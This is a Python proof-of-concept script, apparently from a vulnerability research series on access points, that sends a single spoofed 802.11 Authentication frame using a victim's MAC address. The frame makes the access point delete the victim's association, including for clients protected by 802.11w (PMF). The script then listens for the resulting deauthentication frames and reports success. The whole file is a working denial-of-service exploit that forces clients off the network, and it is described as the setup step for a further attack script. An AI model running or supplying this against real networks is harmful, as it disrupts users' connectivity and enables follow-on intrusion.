#!/usr/bin/env python3
"""One spoofed Authentication frame removes a connected client's record, PMF (802.11w) clients included.

No passphrase. --victim is the address of a client that is connected to the access point. One frame is sent with
Address 2 = victim:
  --alg 1  (Shared Key algorithm) to the victim's OWN BSSID: the record is deleted in the authentication handler.
  --alg 0  (Open System) to ANOTHER BSSID of the same access point (other band or guest network): the record on
           the victim's own BSS is deleted when the address shows up on a different BSS.
The client loses its session and has to log in again. That is also what 03_stale_sae_zero_pmk.py needs first.
The effect is visible on the air: the access point starts answering the victim's protected frames with
Deauthentication/Disassociation "class 2/3 frame received from non-authenticated station".
"""
import time
import os as _os, sys as _sys; _sys.path.insert(0, _os.path.dirname(_os.path.abspath(__file__)))
from mtkpoc import dot11 as d, air as A


def main():
    p = A.base_parser(__doc__, ssid=False)
    p.add_argument('--victim', required=True); p.add_argument('--alg', type=int, choices=(0, 1), default=1)
    a = p.parse_args()
    air = A.Air(a); v = d.mac(a.victim); air.listen()
    air.send(d.auth(air.bssid, v, alg=a.alg, tseq=1, seq=1), 'spoofed authentication frame'); t0 = time.time()
    A.say('ONE Authentication frame sent (algorithm %d, Address 2 = %s)' % (a.alg, d.macs(v)))
    seen = 0
    while time.time() - t0 < 6:
        f, reason = air.wait(air.to(v, d.reason_of), 1.0)
        if f: seen += 1; A.say('access point -> victim: %s, reason %d' % ('Deauthentication' if f[0] == 0xc0 else 'Disassociation', reason))
        if seen >= 3: break
    print('RESULT:', 'the access point now treats the victim as not authenticated' if seen else 'no deauthentication towards the victim seen '
          '(with --alg 0 they come from the victim\'s own BSSID, which this run does not listen to; check the client)')
    air.close()


if __name__ == '__main__':
    main()
